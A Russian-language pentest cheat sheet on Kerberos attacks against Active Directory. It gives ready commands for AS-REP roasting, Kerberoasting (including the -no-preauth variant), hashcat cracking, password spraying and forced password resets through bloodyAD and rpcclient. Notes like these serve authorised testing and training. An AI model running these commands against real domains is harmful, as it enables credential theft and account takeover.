[← назад](README.md)

# Kerberos Attacks

## Подготовка списка юзеров (под нужный формат `-usersfile`)
Если юзернеймы добыты enum-тулзой вида `kerbrute userenum` (вывод строками
`VALID USERNAME: user@domain.loc`) — очистить до голых логинов перед тем,
как скормить `impacket-GetNPUsers`/`GetUserSPNs`:
```bash
grep "VALID USERNAME" valid_users.txt | awk '{print $NF}' | sed 's/@<domain>//' > clean_users.txt
```
(Аналогичная очистка под вывод RID-brute (`nxc --rid-brute`) — в
[01-recon/smb-enum.md](../01-recon/smb-enum.md).)

## AS-REP Roasting
Работает для юзеров с отключённым Kerberos pre-authentication. Не требует
пароля:
```bash
impacket-GetNPUsers <domain>/ -usersfile users_domain.txt -format hashcat \
  -outputfile asrep_hashes.txt -dc-ip <dc-ip>

# явно без пароля:
impacket-GetNPUsers <domain>/ -usersfile users.txt -format hashcat \
  -outputfile hashes.txt -no-pass -dc-ip <dc-ip>

# против одного известного юзера (например Guest):
impacket-GetUserSPNs '<domain>/Guest' -dc-ip '<dc-ip>' -request
```
Кракинг:
```bash
hashcat -m 18200 -D 1 asrep_hashes.txt /usr/share/wordlists/rockyou.txt
```

## Kerberoasting
Требует валидные креды любого доменного юзера (запрашивает TGS для
service-аккаунтов с SPN):
```bash
impacket-GetUserSPNs '<domain>/<user>:<password>' -dc-ip '<dc-ip>' -request
```
Кракинг (RC4, `etype 23`):
```bash
hashcat -m 13100 -D 1 hash.txt /usr/share/wordlists/rockyou.txt
```

### Kerberoasting без доменных кредов (`-no-preauth`)
Отдельная техника (она же "Targeted Kerberoasting" / "AS-requested STs",
описана Semperis, реализована в Impacket как `GetUserSPNs.py -no-preauth`,
PR #1413) — **не путать с AS-REP Roasting выше**, хотя обе опираются на
отключённую Kerberos pre-authentication. Нужен **хотя бы один** известный
юзернейм с `DONT_REQ_PREAUTH` (найден, например, через BloodHound/
ldapsearch) — через него запрашивается не TGT (как в AS-REP Roasting), а
**TGS** для остальных юзеров/SPN из `-usersfile`, не предоставляя пароль/
хэш самому атакующему.
```bash
impacket-GetUserSPNs -no-preauth "<no-preauth-user>" -usersfile users.txt \
  -dc-ip <dc-ip> "<domain>/"
```
`-no-preauth <user>` — имя того самого известного no-preauth юзера (не
цель атаки, а "пропуск" для авторизации запроса). Тулза именно
`GetUserSPNs` (Kerberoasting), а не `GetNPUsers` (AS-REP Roasting) — у
последнего такого флага нет. `<domain>/` — со слешем в конце, без имени
пользователя после него.

Результат — хэш в формате `$krb5tgs$23$...` (TGS, не AS-REP!), кракинг —
тем же режимом, что и обычный Kerberoasting:
```bash
hashcat -m 13100 -D 1 hash.txt /usr/share/wordlists/rockyou.txt
```

## Password spray после получения первого пароля
Один подобранный пароль часто подходит нескольким аккаунтам (пароль по
умолчанию/политика "смени после первого входа"):
```bash
nxc smb <dc-ip> -u users_domain.txt -p '<password>' --continue-on-success
```

## Принудительная смена пароля через bloodyAD / rpcclient
Если найдена учётка с правом `ForceChangePassword` на другого юзера:
```bash
bloodyad --host <dc-ip> -d <domain> -u <user> -p '<password>' \
  set password <target_user> '<new_password>'

# альтернативно через rpcclient:
rpcclient -U "<DOMAIN>/<user>%<password>" <dc-ip>
#   setuserinfo2 <target_user> 23 "<new_password>"
```
После смены пароля — повторный Kerberoast/логин под этим юзером.
